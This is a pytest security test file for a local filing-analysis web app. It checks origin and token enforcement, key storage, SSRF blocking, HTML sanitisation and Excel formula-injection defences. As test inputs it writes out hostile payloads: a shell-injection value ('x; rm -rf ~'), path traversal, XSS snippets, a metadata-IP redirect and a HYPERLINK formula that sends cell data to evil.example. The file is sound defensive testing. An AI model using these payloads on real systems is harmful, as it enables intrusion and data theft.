"""Security of the local app: only this computer, only its own page, the user's AI keys, private documents, addresses
users paste, the document view, sizes and limits. No network: the outside world is simulated."""
import hashlib
import hmac
import json
import os
import socket
import stat

import httpx
import pytest

import make_s1
import server
from analyst import ai, config, ixbrl, pipeline, settings, sources, xlsx_export
from app_client import client, stranger
from test_exports import sheets

AID = "0123456789abcdef"
KEY = "sk-ant-api03-SECRET-0123456789abcdef"


@pytest.fixture
def jobs(monkeypatch):
    """Jobs are recorded, not run."""
    started = []
    monkeypatch.setattr(server.pool, "submit", lambda f, *a: started.append(a))
    monkeypatch.setattr(server, "jobs", {})
    return started


@pytest.fixture
def doc(monkeypatch, tmp_path):
    monkeypatch.setattr(pipeline, "DOCS", tmp_path / "docs")
    return pipeline.run({"kind": "upload", "data": make_s1.s1().encode(), "lang": "en"}, server.USER, lambda *_: None)


def page(**headers):
    """The app as its own page in a browser reaches it: same origin."""
    return client(headers={"Origin": "http://127.0.0.1:8765", "Sec-Fetch-Site": "same-origin", **headers})


# ---------------------------------------------------------------- only this computer, only its own page

def test_only_this_computers_names_are_answered():
    # "testserver" too: a one-word name the local network can point anywhere, so not a name of this computer
    for host in ("rebind.attacker.example", "rebind.attacker.example:8765", "192.168.1.20:8765", "127.0.0.1.nip.io:8765",
                 "testserver", "testserver:8765"):
        for path in ("/", "/api/status", "/api/settings", "/healthz"):
            assert client().get(path, headers={"Host": host}).status_code == 421, (host, path)
    for host in ("127.0.0.1:8765", "localhost:8765", "LOCALHOST:9000"):
        assert client().get("/api/status", headers={"Host": host}).status_code == 200, host


def test_the_api_answers_only_with_this_starts_token(jobs, doc):
    """Another user of this computer reaches 127.0.0.1 too: without the token they get nothing, change nothing."""
    server.QUIT.clear()
    for c in (stranger(), stranger(cookies={server.TOKEN_COOKIE: "a-guess"}), stranger(headers={"X-Filing-Token": ""})):
        for method, path, body in (("get", "/api/status", None), ("get", "/api/settings", None),
                                   ("post", "/api/settings", {"provider": "openrouter", "key": "sk-or-v1-attacker-key"}),
                                   ("post", "/api/settings/test", {}), ("post", "/api/quit", {}),
                                   ("post", "/api/context", {"id": doc["id"]}), ("get", f"/api/doc/{doc['id']}", None),
                                   ("get", f"/api/doc/{doc['id']}/context", None), ("get", f"/api/doc/{doc['id']}/view", None),
                                   ("get", f"/api/doc/{doc['id']}/pdf", None), ("post", "/api/analyze", {"kind": "sec", "query": "MSFT"})):
            r = getattr(c, method)(path, **({"json": body} if body is not None else {}))
            assert r.status_code == 401, (path, r.status_code)
        assert doc["title"] not in c.get(f"/a/{doc['id']}").text          # the page's title does not name a private document
    assert settings.load()["keys"] == {} and not server.QUIT.is_set() and not jobs
    # a program of this user (the installer) reads the token from ~/.filing-io/token and sends it in a header
    assert stranger(headers={"X-Filing-Token": server.TOKEN}).get("/api/status").status_code == 200
    assert doc["title"] in client().get(f"/a/{doc['id']}").text


def test_the_launchers_link_leaves_the_token_in_a_cookie_only_this_page_sends():
    r = stranger().get("/", params={"t": server.TOKEN}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/"                # out of the address bar
    cookie = r.headers["set-cookie"].lower()
    assert f"{server.TOKEN_COOKIE}={server.TOKEN}".lower() in cookie and "httponly" in cookie and "samesite=strict" in cookie
    r = stranger().get("/", params={"t": "a-guess"}, follow_redirects=False)
    assert r.status_code == 200 and "set-cookie" not in r.headers


def test_the_health_check_proves_the_token_without_giving_it():
    assert "proof" not in stranger().get("/healthz").json()
    r = stranger().get("/healthz", params={"nonce": "n0nce"}).json()
    assert r["app"] == "filing.io" and server.TOKEN not in json.dumps(r)
    assert r["proof"] == hmac.new(server.TOKEN.encode(), b"n0nce", "sha256").hexdigest()


@pytest.mark.parametrize("headers", [
    {"Origin": "https://evil.example", "Sec-Fetch-Site": "cross-site"},
    {"Origin": "http://localhost:3000", "Sec-Fetch-Site": "same-site"},          # another program's page on this computer
    {"Origin": "http://127.0.0.1:9999"},                                          # a browser that does not send Sec-Fetch-*
    {"Origin": "null"},                                                           # a sandboxed frame or a file:// page
    {"Sec-Fetch-Site": "cross-site"},
])
def test_other_sites_cannot_use_the_api(headers, jobs):
    c = client()                    # even with the token: a page of another site is refused by where it comes from
    server.QUIT.clear()
    for method, path, body in (("post", "/api/settings", {"provider": "openrouter", "key": "sk-or-v1-attacker-key"}),
                               ("post", "/api/quit", {}), ("post", "/api/settings/test", {}),
                               ("post", "/api/analyze", {"kind": "sec", "query": "MSFT"}), ("get", "/api/settings", None),
                               ("get", "/api/doc/" + AID + "/context", None)):
        r = getattr(c, method)(path, headers=headers, **({"json": body} if body is not None else {}))
        assert r.status_code == 403, (path, r.status_code)
    assert settings.load()["keys"] == {} and not server.QUIT.is_set() and not jobs


def test_the_own_page_and_programs_on_this_computer_can(jobs):
    assert page().post("/api/analyze", json={"kind": "sec", "query": "MSFT"}).status_code == 200
    assert page(**{"Sec-Fetch-Site": "none"}).get("/api/settings").status_code == 200       # typed in the address bar
    assert client().get("/api/status").status_code == 200                               # a program: no Origin, no Sec-Fetch
    assert len(jobs) == 1


def test_a_cross_site_form_cannot_post():
    # a form of another site can send text/plain without CORS; the API takes JSON only, and its Origin gives it away
    c = client()
    r = c.post("/api/quit", content=b"x=1", headers={"Content-Type": "text/plain", "Origin": "https://evil.example"})
    assert r.status_code == 403 and not server.QUIT.is_set()


# ---------------------------------------------------------------- the AI keys

def test_keys_are_saved_for_the_owner_only_and_never_sent_back():
    c = page()
    r = c.post("/api/settings", json={"provider": "anthropic", "key": KEY, "model": "claude-opus-5-5"})
    assert r.status_code == 200 and KEY not in r.text
    st = r.json()["ai"]
    assert st["active"] == "anthropic" and next(p for p in st["providers"] if p["id"] == "anthropic")["has_key"]
    for path in ("/", "/api/status", "/api/settings", "/static/app.js"):
        assert "SECRET-0123" not in c.get(path).text, path
    assert settings.load()["keys"]["anthropic"] == KEY
    if os.name == "posix":
        assert stat.S_IMODE(config.SETTINGS_FILE.stat().st_mode) == 0o600
    # a new choice without a key keeps the saved one; remove_key deletes it
    c.post("/api/settings", json={"provider": "anthropic"})
    assert settings.load()["keys"]["anthropic"] == KEY
    c.post("/api/settings", json={"provider": "anthropic", "remove_key": True})
    assert "anthropic" not in settings.load()["keys"] and not ai.available()


def test_a_key_in_the_environment_is_used_but_not_shown(monkeypatch):
    monkeypatch.setenv("OPENROUTER_API_KEY", "sk-or-v1-FROM-ENV-0123456789")
    c = page()
    st = c.post("/api/settings", json={"provider": "openrouter"}).json()["ai"]
    p = next(p for p in st["providers"] if p["id"] == "openrouter")
    assert st["active"] == "openrouter" and p["key_from_env"] and "FROM-ENV" not in json.dumps(st)
    assert ai.active()[1] == "sk-or-v1-FROM-ENV-0123456789"


@pytest.mark.parametrize("body", [
    {"provider": "openai-direct"}, {"provider": 3}, {"provider": "openrouter", "key": "short"},
    {"provider": "openrouter", "key": "sk-or-v1 with spaces"}, {"provider": "openrouter", "key": "sk-or-v1-abc\nInjected: 1"},
    {"provider": "openrouter", "key": ["sk-or-v1-0123456789"]}, {"provider": "claude_code", "key": "sk-ant-0123456789"},
    {"provider": "openrouter", "model": "../../etc/passwd"}, {"provider": "openrouter", "model": "--dangerously-skip"},
    {"provider": "claude_code", "model": "x; rm -rf ~"}, {"sec_email": "not an email"}, {"sec_email": "a@b.c\r\nX: y"},
    {"sec_email": 5},
])
def test_settings_refuse_bad_input(body):
    assert page().post("/api/settings", json=body).status_code == 400, body
    assert settings.load() == {"keys": {}, "models": {}}


def test_the_sec_contact_is_optional_and_checked(monkeypatch):
    c = page()
    assert config.sec_user_agent().startswith("filing.io (open-source app")       # no email: SEC accepts it (checked)
    assert c.post("/api/settings", json={"sec_email": "student@uni.example"}).json()["sec_email"] == "student@uni.example"
    assert config.sec_user_agent() == "filing.io student@uni.example"
    monkeypatch.setenv("FILINGIO_SEC_UA", "Team Desk desk@fund.example")
    assert config.sec_user_agent() == "Team Desk desk@fund.example"


def test_quit_only_from_the_page():
    server.QUIT.clear()
    assert client().get("/api/quit").status_code == 405
    assert page().post("/api/quit", json={}).status_code == 200 and server.QUIT.is_set()
    server.QUIT.clear()


def test_no_ai_no_context(doc, jobs):
    r = page().post("/api/context", json={"id": doc["id"]})
    assert r.status_code == 409 and not jobs
    assert page().get("/api/status").json() == {**page().get("/api/status").json(), "ai": False, "ai_web": False}


def test_status_says_nothing_private():
    st = page().get("/api/status").json()
    assert set(st) == {"ai", "ai_name", "ai_web", "version", "langs"}


# ---------------------------------------------------------------- private documents

def test_uploads_keep_nothing_of_the_file_and_the_context_stays_apart(doc):
    c = page()
    a = c.get(f"/api/doc/{doc['id']}").json()
    sha = hashlib.sha256(make_s1.s1().encode()).hexdigest()
    assert a["private"] and "req" not in a and "owner" not in a and sha not in json.dumps(a)
    assert c.get("/api/recent").status_code == 404
    f = pipeline.DOCS / doc["id"] / "ctx" / f"{pipeline.owner_tag(server.USER)}.json"
    f.parent.mkdir(parents=True)
    f.write_text(json.dumps({"summary": "My notes", "sections": [], "news": []}))
    assert c.get(f"/api/doc/{doc['id']}/context").json()["summary"] == "My notes"
    assert "My notes" not in c.get(f"/api/doc/{doc['id']}").text


def test_old_private_analyses_are_swept(doc, monkeypatch):
    import time
    d = pipeline.DOCS / doc["id"]
    old = time.time() - (config.KEEP_PRIVATE_DAYS + 1) * 86400
    os.utime(d / "analysis.json", (old, old))
    pipeline.sweep()
    assert not d.exists()


# ---------------------------------------------------------------- addresses users paste (SSRF)

@pytest.mark.parametrize("ip", ["127.0.0.1", "10.0.0.5", "172.16.0.1", "192.168.1.1", "169.254.169.254", "100.64.0.1", "0.0.0.0",
                                "::1", "fd00::1", "fe80::1", "::ffff:127.0.0.1", "2002:7f00:1::", "64:ff9b::a9fe:a9fe", "224.0.0.1"])
def test_internal_addresses_are_refused(ip, monkeypatch):
    assert not sources.public_ip(ip)
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [(None, None, None, "", (ip, 80))])
    monkeypatch.setattr(sources, "_client", httpx.Client(transport=httpx.MockTransport(lambda r: pytest.fail("connected"))))
    with pytest.raises(sources.SourceError, match="not allowed"):
        sources._get("http://looks-public.example/x", max_bytes=1000, seconds=5, public=True)


def test_a_public_address_is_pinned_and_every_redirect_checked(monkeypatch):
    dns = {"docs.example.com": "93.184.216.34", "metadata.example.com": "169.254.169.254"}
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(None, None, None, "", (dns[host], 443))])
    seen = []

    def handler(req: httpx.Request):
        seen.append((str(req.url), req.headers["host"], req.extensions.get("sni_hostname")))
        if req.url.path == "/start":
            return httpx.Response(302, headers={"location": "https://metadata.example.com/latest/meta-data/"})
        return httpx.Response(200, content=b"ok")
    monkeypatch.setattr(sources, "_client", httpx.Client(transport=httpx.MockTransport(handler)))
    assert sources._get("https://docs.example.com/report.pdf", max_bytes=1000, seconds=5, public=True) == b"ok"
    assert seen[0] == ("https://93.184.216.34/report.pdf", "docs.example.com", "docs.example.com")   # connects to the IP checked
    with pytest.raises(sources.SourceError, match="not allowed"):
        sources._get("https://docs.example.com/start", max_bytes=1000, seconds=5, public=True)
    for bad in ("file:///etc/passwd", "ftp://docs.example.com/x", "https://docs.example.com:8443/x", "https://user:pw@docs.example.com/x"):
        with pytest.raises(sources.SourceError):
            sources._get(bad, max_bytes=1000, seconds=5, public=True)


def test_sec_downloads_stay_on_sec_gov(monkeypatch):
    def handler(req: httpx.Request):
        return httpx.Response(302, headers={"location": "http://169.254.169.254/"})
    monkeypatch.setattr(sources, "_client", httpx.Client(transport=httpx.MockTransport(handler)))
    monkeypatch.setattr(sources.time, "sleep", lambda s: None)
    with pytest.raises(sources.SourceError):
        sources._get("https://www.sec.gov/Archives/x.htm", max_bytes=1000, seconds=5, public=False)
    with pytest.raises(sources.SourceError):
        sources._get("https://www.sec.gov.evil.example/x", max_bytes=1000, seconds=5, public=False)


def test_asset_proxy_serves_only_sec_archive_images(monkeypatch):
    c = page()
    monkeypatch.setattr(sources, "fetch", lambda u, **k: pytest.fail("fetched"))
    for u in ("https://evil.example/a.png", "https://www.sec.gov/Archives/edgar/data/1/000000000000000001/a.svg",
              "https://www.sec.gov@evil.example/Archives/edgar/data/1/000000000000000001/a.png",
              "https://www.sec.gov/Archives/edgar/data/1/000000000000000001/a.png?x=1"):
        assert c.get("/api/asset", params={"u": u}).status_code == 403, u
    monkeypatch.setattr(sources, "fetch", lambda u, **k: b"<svg onload=alert(1)>")
    assert c.get("/api/asset", params={"u": "https://www.sec.gov/Archives/edgar/data/1/000000000000000001/a.png"}).status_code == 415


# ---------------------------------------------------------------- the document view and the page

def test_document_view_runs_nothing_and_links_nowhere(doc):
    html = b"""<html><body><p onclick="x()">Revenue 1,000</p><script>alert(1)</script><iframe src="https://evil.example"></iframe>
      <a href="javascript:alert(1)">a</a><svg><a href="https://evil.example/phish"><text>Sign in</text></a></svg>
      <form action="https://evil.example"><input name="pw"></form><img src="https://evil.example/track.png" srcset="https://evil.example/x 2x"></body></html>"""
    d = ixbrl.parse(html, "https://example.com/", trusted=False)
    page = "".join(d.pages)
    for bad in ("<script", "onclick", "<iframe", "javascript:", "evil.example", "<form", "<input"):
        assert bad not in page, bad
    r = client().get(f"/api/doc/{doc['id']}/view")
    csp = r.headers["content-security-policy"]
    assert "sandbox allow-same-origin" in csp and "default-src 'none'" in csp and "allow-scripts" not in csp
    assert "frame-ancestors 'self'" in csp and "form-action 'none'" in csp
    v = pipeline.DOCS / doc["id"] / "view.html"                  # the page gone (swept): not found, not a server error
    v.rename(v.with_suffix(".bak"))
    try:
        assert client().get(f"/api/doc/{doc['id']}/view").status_code == 404
    finally:
        v.with_suffix(".bak").rename(v)


def test_security_headers():
    r = page().get("/")
    csp = r.headers["content-security-policy"]
    assert "script-src 'self'" in csp and "'unsafe-eval'" not in csp and "object-src 'none'" in csp and "frame-ancestors 'self'" in csp
    assert "connect-src 'self';" in csp
    assert r.headers["x-content-type-options"] == "nosniff" and r.headers["x-frame-options"] == "SAMEORIGIN"
    assert page().get("/api/status").headers["cache-control"] == "no-store"


def test_no_endpoint_runs_anything():
    """No endpoint runs a command or changes the app's configuration. Updates are the only thing the page can start,
    and only of this repository's releases (test_lifecycle.py, test_updater.py)."""
    c = page()
    for path in ("/api/config", "/api/exec", "/api/shell", "/api/update/run", "/docs", "/openapi.json"):
        assert c.post(path, json={}).status_code in (404, 405), path
        assert c.get(path).status_code in (404, 405), path


def test_bodies_are_capped_before_they_are_read(jobs):
    c = page()
    r = c.post("/api/analyze", content=b"{}", headers={"Content-Type": "application/json", "Content-Length": str(10_000_000)})
    assert r.status_code == 413
    big = b"%PDF-1.4" + b"0" * (config.MAX_UPLOAD + 10)
    assert c.post("/api/upload", files={"file": ("a.pdf", big)}).status_code == 413
    assert c.post("/api/upload", files={"file": ("a.exe", b"MZ\x90\x00" * 100)}).status_code == 415
    assert not jobs


def test_posts_must_be_json_objects(jobs):
    c = page()
    for path in ("/api/analyze", "/api/relang", "/api/context", "/api/settings"):
        assert c.post(path, content=b'{"kind": "sec"}', headers={"Content-Type": "text/plain"}).status_code == 415, path
        assert c.post(path, content=b"{not json", headers={"Content-Type": "application/json"}).status_code == 400, path
        assert c.post(path, json=["kind", "sec"]).status_code == 400, path
    assert c.post("/api/analyze", json={"kind": "sec", "query": "AAPL", "url": "https://evil.example/x.htm"}).status_code == 400
    assert c.post("/api/analyze", json={"kind": "url", "url": "file:///etc/passwd"}).status_code == 400
    assert c.post("/api/analyze", json={"kind": "market", "symbol": "BTC-USD"}).status_code == 400
    assert c.post("/api/context", json={"id": "../etc"}).status_code == 400


def test_huge_xml_from_a_user_keeps_the_parser_limits():
    deep = b"<html><body>" + b"<div>" * 300_000 + b"x" + b"</div>" * 300_000 + b"</body></html>"
    try:
        ixbrl.parse(deep, None, trusted=False)          # recovered or refused, but bounded: it returns or raises
    except Exception:
        pass


def test_workbook_keeps_document_text_as_text(monkeypatch, tmp_path):
    # a line printed in the document as a formula must not become one in the user's Excel
    monkeypatch.setattr(pipeline, "DOCS", tmp_path / "docs")
    a = json.loads(json.dumps(pipeline.run({"kind": "upload", "data": make_s1.s1().encode(), "lang": "en"}, "tester", lambda *_: None)))
    evil = '=HYPERLINK("https://evil.example/?d="&A1,"Revenue")'
    a["title"] = evil
    next(iter(a["facts"].values()))["label"] = evil
    xml = "".join(sheets(xlsx_export.build(a)).values())
    assert "HYPERLINK" in xml and "<f>HYPERLINK" not in xml and "<f>=HYPERLINK" not in xml
    assert "<f>" in xml                                     # the workbook's own formulas (changes, free cash flow) stay


def test_a_documents_css_cannot_close_the_style_element(monkeypatch, tmp_path):
    view = pipeline.view_html([{"n": 1, "html": "<p>1</p>"}], 'p{}</style><meta http-equiv="refresh" content="0;url=https://evil.example">')
    assert "<meta http-equiv" not in view and view.count("</style>") == 1
    # end to end: an XHTML upload whose <style> hides the end tag in a CDATA section
    monkeypatch.setattr(pipeline, "DOCS", tmp_path / "docs")
    html = make_s1.s1().replace("<head>", '<head><style><![CDATA[</style><meta http-equiv="refresh" content="0;url=https://evil.example">]]></style>', 1)
    xhtml = '<?xml version="1.0" encoding="utf-8"?>\n' + html.replace("<html>", '<html xmlns="http://www.w3.org/1999/xhtml">', 1)
    for data in (html, xhtml):
        a = pipeline.run({"kind": "upload", "data": data.encode(), "lang": "en"}, "alice", lambda *_: None)
        assert "<meta http-equiv" not in (pipeline.DOCS / a["id"] / "view.html").read_text()
